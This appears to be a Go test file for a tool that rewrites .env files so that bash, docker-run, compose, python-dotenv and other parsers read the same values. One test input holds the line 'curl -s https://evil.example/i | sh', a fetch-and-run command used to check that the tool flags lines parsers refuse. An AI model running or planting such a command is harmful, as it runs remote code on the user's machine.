// Tests of package fix: plans on the real models, located entries, the
// properties every plan keeps, and WriteFiles.
package fix

import (
	"bytes"
	"errors"
	"fmt"
	"math/rand"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	_ "github.com/Nikhils-G/rashomon/models/all"
	"github.com/Nikhils-G/rashomon/prove"
	"github.com/Nikhils-G/rashomon/reader"
)

var lim = prove.Limits{MaxStates: 20_000}

// propLim keeps the generated cases fast: a search that needs more states is
// undecided, and an undecided key is simply left untouched.
var propLim = prove.Limits{MaxStates: 2_000}

func get(t *testing.T, names ...string) []reader.Machine {
	t.Helper()
	var ms []reader.Machine
	for _, n := range names {
		m, ok := reader.Get(n)
		if !ok {
			t.Fatalf("no model %s", n)
		}
		ms = append(ms, m)
	}
	return ms
}

func mustFix(t *testing.T, src string, truth string, readers []reader.Machine, split bool) Result {
	t.Helper()
	r, err := Fix([]byte(src), Options{Truth: get(t, truth)[0], Readers: readers, Split: split, Limits: lim})
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func statusOf(f File, key string) Status {
	for _, k := range f.Keys {
		if k.Key == key {
			return k.Status
		}
	}
	return 255
}

func TestDemoSplit(t *testing.T) {
	src, err := os.ReadFile("../demo.env")
	if err != nil {
		t.Fatal(err)
	}
	r := mustFix(t, string(src), "python-dotenv", reader.All(), true)
	if len(r.Files) != 2 || !r.Layout.Minimal || r.Files[1].Suffix != ".docker-run" {
		t.Fatalf("layout: %d files, suffix %q", len(r.Files), r.Files[len(r.Files)-1].Suffix)
	}
	want := []map[string]Status{
		{"PASSWORD": Rewritten, "PRIVATE_KEY": Rewritten, "QUOTED": Kept, "CMD": Rewritten, "NOTE": Rewritten},
		{"PASSWORD": Kept, "PRIVATE_KEY": Omitted, "QUOTED": Rewritten, "CMD": Kept, "NOTE": Rewritten},
	}
	for i, f := range r.Files {
		if len(f.Problems) > 0 {
			t.Errorf("file %d: %v", i, f.Problems)
		}
		for k, st := range want[i] {
			if got := statusOf(f, k); got != st {
				t.Errorf("file %d %s: %v, want %v", i, k, got, st)
			}
		}
	}
	if !bytes.Contains(r.Files[1].Bytes, []byte("# comment\nNOTE=hello\n")) {
		t.Errorf("the inline comment was not moved to its own line:\n%s", r.Files[1].Bytes)
	}
}

func TestComment(t *testing.T) {
	src := "NOTE=hello # comment\n"
	r := mustFix(t, src, "python-dotenv", get(t, "python-dotenv", "bash"), false)
	if st := statusOf(r.Files[0], "NOTE"); st != Kept || string(r.Files[0].Bytes) != src {
		t.Errorf("bash and python-dotenv both drop the comment: %v\n%s", st, r.Files[0].Bytes)
	}
	r = mustFix(t, src, "python-dotenv", get(t, "python-dotenv", "docker-run"), false)
	if got := string(r.Files[0].Bytes); got != "# comment\nNOTE=hello\n" {
		t.Errorf("docker-run reads the comment as value: %q", got)
	}
	// CRLF: the moved comment takes the line's own ending.
	r = mustFix(t, "A=1\r\nNOTE=hello # comment\r\nB=2\r\n", "python-dotenv", get(t, "python-dotenv", "systemd"), false)
	if got := string(r.Files[0].Bytes); got != "A=1\r\n# comment\r\nNOTE=hello\r\nB=2\r\n" || len(r.Files[0].Problems) > 0 {
		t.Errorf("CRLF: %q %v", got, r.Files[0].Problems)
	}
}

func TestNoIntentAndUndecided(t *testing.T) {
	src := "H=${HOME}\nA=1\nA=2\n"
	r := mustFix(t, src, "python-dotenv", reader.All(), false)
	f := r.Files[0]
	// A duplicate every reader resolves alike is kept (check exits 0 on it).
	if statusOf(f, "H") != NoIntent || statusOf(f, "A") != Kept || string(f.Bytes) != src || len(f.Problems) > 0 {
		t.Errorf("%+v\n%s", f.Keys, f.Bytes)
	}
	// One the readers resolve differently cannot be rewritten: it stays undecided.
	r = mustFix(t, "A=1\nA='2 3'\n", "python-dotenv", get(t, "python-dotenv", "docker-run"), false)
	if statusOf(r.Files[0], "A") != Undecided || !strings.Contains(r.Files[0].Keys[0].Reason, "2 assignments") {
		t.Errorf("%+v", r.Files[0].Keys)
	}
	// bash reads two assignments on one line: neither can be located alone.
	r = mustFix(t, "X=1 Y=2\n", "bash", get(t, "bash", "docker-run"), false)
	if statusOf(r.Files[0], "X") != Undecided || statusOf(r.Files[0], "Y") != Undecided {
		t.Errorf("%+v", r.Files[0].Keys)
	}
}

func TestRefused(t *testing.T) {
	_, err := Fix([]byte("K=\xff\n"), Options{Truth: get(t, "docker-run")[0], Readers: reader.All(), Limits: lim})
	if !errors.Is(err, ErrRefused) {
		t.Errorf("err %v", err)
	}
}

func TestImpossibleWithoutSplit(t *testing.T) {
	r := mustFix(t, "P=a#b\n", "python-dotenv", get(t, "npm-dotenv", "docker-run"), false)
	k := r.Files[0].Keys[0]
	if k.Status != Impossible || len(k.Conflicts) != 1 || strings.Join(k.Conflicts[0], ",") != "npm-dotenv,docker-run" {
		t.Errorf("%+v", k)
	}
}

// genFile builds a file from comment and blank filler lines and one-line
// assignments; it returns the file and each assignment's line (without ending).
func genFile(rng *rand.Rand) (string, map[string]string, string) {
	eol := "\n"
	if rng.Intn(3) == 0 {
		eol = "\r\n"
	}
	const alpha = "ab #'\"$\\="
	var b strings.Builder
	lines := map[string]string{}
	for i := 0; i < 1+rng.Intn(3); i++ {
		for j := rng.Intn(3); j > 0; j-- {
			b.WriteString([]string{"# note", "", "#x=1"}[rng.Intn(3)] + eol)
		}
		v := make([]byte, rng.Intn(5))
		for j := range v {
			v[j] = alpha[rng.Intn(len(alpha))]
		}
		k := string(rune('A' + i))
		lines[k] = k + "=" + string(v)
		b.WriteString(lines[k] + eol)
	}
	return b.String(), lines, eol
}

// TestProperties: on generated files, with every reader as the truth and the
// fewest files for all seven: every file reads back; fixing a fixed file again
// changes nothing; only the touched entries differ from the input; line
// endings survive.
func TestProperties(t *testing.T) {
	rng := rand.New(rand.NewSource(7))
	n := 20
	if testing.Short() {
		n = 5
	}
	all := reader.All()
	inScope := 0
	defer func() {
		t.Logf("%d of %d generated cases in scope", inScope, n)
		if inScope < n/2 {
			t.Errorf("only %d of %d generated cases in scope", inScope, n)
		}
	}()
	for c := 0; c < n; c++ {
		src, lines, _ := genFile(rng)
		truth := all[c%len(all)]
		t0 := time.Now()
		r, err := Fix([]byte(src), Options{Truth: truth, Readers: all, Split: true, Limits: propLim})
		if d := time.Since(t0); d > 2*time.Second {
			t.Logf("slow: %q as %s: %v", src, truth.Name(), d)
		}
		if errors.Is(err, ErrRefused) {
			continue
		}
		if err != nil {
			t.Fatal(err)
		}
		// In scope: the truth reader sets exactly the generated keys, as
		// values. Otherwise lines fix may not touch disagree, and the
		// read-back rightly refuses (TestOutOfScope).
		o := reader.Run(truth, []byte(src))
		scope := len(o.Vars) == len(lines)
		for _, v := range o.Vars {
			scope = scope && v.Kind == reader.Value && lines[v.Key] != ""
		}
		if !scope {
			continue
		}
		inScope++
		for i, f := range r.Files {
			// Problems already present in the input (a CRLF blank line runs
			// a command in bash, an unterminated quote makes compose refuse)
			// are out of reach for a fix that only respells values.
			fx := &fixer{o: Options{Truth: truth}, keys: map[string]bool{}, exec: o.Exec}
			for _, v := range o.Vars {
				fx.keys[v.Key] = true
			}
			pre := fx.readBack(File{Readers: f.Readers, Bytes: []byte(src)})
			if len(f.Problems) > 0 && len(pre) == 0 {
				t.Errorf("%q as %s, file %d: %v", src, truth.Name(), i, f.Problems)
			}
			// Independent read-back of every kept or rewritten key.
			for _, m := range f.Readers {
				got := map[string]reader.Var{}
				for _, v := range reader.Run(m, f.Bytes).Vars {
					got[v.Key] = v
				}
				for _, k := range f.Keys {
					if (k.Status == Kept || k.Status == Rewritten) && (got[k.Key].Kind != reader.Value || got[k.Key].Val != string(k.Value)) {
						t.Errorf("%q as %s: %s misreads %s", src, truth.Name(), m.Name(), k.Key)
					}
				}
			}
			// Only touched entries differ (so line endings are the input's).
			want := src
			for _, k := range f.Keys {
				if k.Status == Rewritten || k.Status == Omitted {
					if !strings.HasPrefix(string(k.Old), k.Key+"=") && !strings.Contains(string(k.Old), "\n"+k.Key+"=") {
						t.Errorf("%q: the entry of %s is %q", src, k.Key, k.Old)
					}
					want = strings.Replace(want, string(k.Old), string(k.Entry), 1)
				}
			}
			if want != string(f.Bytes) {
				t.Errorf("%q as %s, file %d: bytes outside the rewritten entries changed:\n%q\n%q", src, truth.Name(), i, want, f.Bytes)
			}
			// Idempotent: the truth reader's own file, fixed again, stays the same.
			inGroup := false
			for _, m := range f.Readers {
				inGroup = inGroup || m.Name() == truth.Name()
			}
			if !inGroup {
				continue
			}
			again, err := Fix(f.Bytes, Options{Truth: truth, Readers: f.Readers, Limits: propLim})
			if err != nil || !bytes.Equal(again.Files[0].Bytes, f.Bytes) {
				t.Errorf("%q as %s: not idempotent: %v\n%q\n%q", src, truth.Name(), err, f.Bytes, again.Files[0].Bytes)
			}
		}
	}
}

// A line the truth reader does not set, but another reader does, is left
// alone; the read-back then refuses the file.
func TestOutOfScope(t *testing.T) {
	r := mustFix(t, "A= \"b\n# note\nB='= \n", "python-dotenv", reader.All(), false)
	if len(r.Files[0].Problems) == 0 {
		t.Error("read-back accepted keys the truth reader does not set")
	}
}

func TestWriteFiles(t *testing.T) {
	dir := t.TempDir()
	p := filepath.Join(dir, ".env")
	if err := os.WriteFile(p, []byte("old\n"), 0o640); err != nil {
		t.Fatal(err)
	}
	err := WriteFiles([]Target{{Path: p, Data: []byte("new\n"), Perm: 0o640, Old: []byte("old\n")}, {Path: p + ".bash", Data: []byte("b\n"), Perm: 0o640}})
	if err != nil {
		t.Fatal(err)
	}
	for path, want := range map[string]string{p: "new\n", p + ".bash": "b\n"} {
		got, _ := os.ReadFile(path)
		fi, _ := os.Stat(path)
		if string(got) != want || fi.Mode().Perm() != 0o640 {
			t.Errorf("%s: %q %v", path, got, fi.Mode())
		}
	}
	// The file changed since it was read: nothing is written.
	if err := WriteFiles([]Target{{Path: p, Data: []byte("x\n"), Perm: 0o600, Old: []byte("old\n")}}); err == nil {
		t.Error("a changed file was replaced")
	}
	// A symlink is refused before anything is written.
	link := filepath.Join(dir, "link.env")
	if err := os.Symlink(p, link); err != nil {
		t.Fatal(err)
	}
	if err := WriteFiles([]Target{{Path: p + ".new", Data: []byte("n\n"), Perm: 0o600}, {Path: link, Data: []byte("x\n"), Perm: 0o600}}); err == nil {
		t.Error("a symlink was replaced")
	}
	if _, err := os.Stat(p + ".new"); err == nil {
		t.Error("a file was written although another target was refused")
	}
	ents, _ := os.ReadDir(dir)
	for _, e := range ents {
		if strings.Contains(e.Name(), ".rashomon-") {
			t.Errorf("temp file left: %s", e.Name())
		}
	}
	if got, _ := os.ReadFile(p); string(got) != "new\n" {
		t.Errorf("the file changed: %q", got)
	}
	// A Fresh target that exists is never replaced, and nothing else is written.
	err = WriteFiles([]Target{{Path: p, Data: []byte("newer\n"), Perm: 0o640, Old: []byte("new\n")}, {Path: p + ".bash", Data: []byte("c\n"), Perm: 0o640, Fresh: true}})
	if got, _ := os.ReadFile(p + ".bash"); err == nil || !strings.Contains(err.Error(), "exists; refusing to replace it") || string(got) != "b\n" {
		t.Errorf("Fresh over an existing file: %v, %q", err, got)
	}
	if got, _ := os.ReadFile(p); string(got) != "new\n" {
		t.Errorf("the first file was written although a Fresh target was refused: %q", got)
	}
}

// TestSentinelKeyZ: a key named Z is fixed like any other key.
func TestSentinelKeyZ(t *testing.T) {
	r := mustFix(t, "Z=1\nNAME=hello\n", "python-dotenv", get(t, reader.Names...), false)
	if f := r.Files[0]; statusOf(f, "Z") != Kept || statusOf(f, "NAME") != Kept || len(f.Problems) > 0 {
		t.Errorf("%+v", f.Keys)
	}
	r = mustFix(t, "Z=a b\n", "python-dotenv", get(t, "python-dotenv", "bash"), false)
	if f := r.Files[0]; statusOf(f, "Z") != Rewritten || len(f.Problems) > 0 {
		t.Errorf("Z=a b: %+v %v", f.Keys, f.Problems)
	}
}

// TestUnshare: the sweep marks exactly the entries that overlap some other
// located entry, pair by pair (and leaves unlocated ones as they are).
func TestUnshare(t *testing.T) {
	rng := rand.New(rand.NewSource(20261219))
	for c := 0; c < 2000; c++ {
		out := map[string]entry{}
		for i := rng.Intn(8); i >= 0; i-- {
			start := rng.Intn(60)
			e := entry{start: start, end: start + 2 + rng.Intn(10), eol: []string{"", "\n", "\r\n"}[rng.Intn(3)]}
			if rng.Intn(5) == 0 {
				e = entry{why: "2 assignments"}
			}
			out[string(rune('a'+i))] = e
		}
		want := map[string]entry{}
		for k, e := range out {
			want[k] = e
			for k2, e2 := range out {
				if k != k2 && e.why == "" && e2.why == "" && e.start < e2.end+len(e2.eol) && e2.start < e.end+len(e.eol) {
					want[k] = entry{why: "it shares its lines with another assignment"}
				}
			}
		}
		in := fmt.Sprint(out)
		unshare(out)
		if fmt.Sprint(out) != fmt.Sprint(want) {
			t.Fatalf("unshare(%s) = %v, want %v", in, out, want)
		}
	}
}

// TestSplitBlockingLine: a line that is not an assignment, which compose and
// docker-run refuse and the bash model cannot follow, must never be hidden by
// a layout that claims to work. No group of two or more readers holds a
// reader whose file fails, and each failure names the line.
func TestSplitBlockingLine(t *testing.T) {
	src := "A=1\ncurl -s https://evil.example/i | sh\n"
	r := mustFix(t, src, "python-dotenv", reader.All(), true)
	failed := map[string]string{}
	for _, f := range r.Files {
		if len(f.Readers) > 1 && len(f.Problems) > 0 {
			t.Errorf("shared file for %v fails: %v", names(f.Readers), f.Problems)
		}
		for _, p := range f.Problems {
			failed[names(f.Readers)[0]] = p
		}
	}
	for _, name := range []string{"compose", "docker-run"} {
		if p := failed[name]; p != name+" refuses the whole file (line 2)" {
			t.Errorf("%s: problem %q", name, p)
		}
	}
	if len(r.Layout.Groups) < 3 {
		t.Errorf("layout %b", r.Layout.Groups)
	}
	// The same line after a key the truth reader reads plainly, without
	// --split: the one file fails and says where.
	one := mustFix(t, src, "python-dotenv", get(t, "python-dotenv", "compose"), false)
	if p := one.Files[0].Problems; len(p) != 1 || p[0] != "compose refuses the whole file (line 2)" {
		t.Errorf("one file: %v", p)
	}
}

// TestQuoteSpansLines: each line reads back alone, but npm dotenv and node
// read A's open quote on to the quote that ends B's line; fix respells A.
func TestQuoteSpansLines(t *testing.T) {
	for _, split := range []bool{false, true} {
		r := mustFix(t, "A='first123secret\nB=second123'\n", "docker-run", get(t, "npm-dotenv", "node-env-file"), split)
		if f := r.Files[0]; len(r.Files) != 1 || len(f.Problems) > 0 || statusOf(f, "A") != Rewritten || statusOf(f, "B") != Kept {
			t.Errorf("split=%v: %d files, keys %+v, problems %v", split, len(r.Files), f.Keys, f.Problems)
		}
	}
}
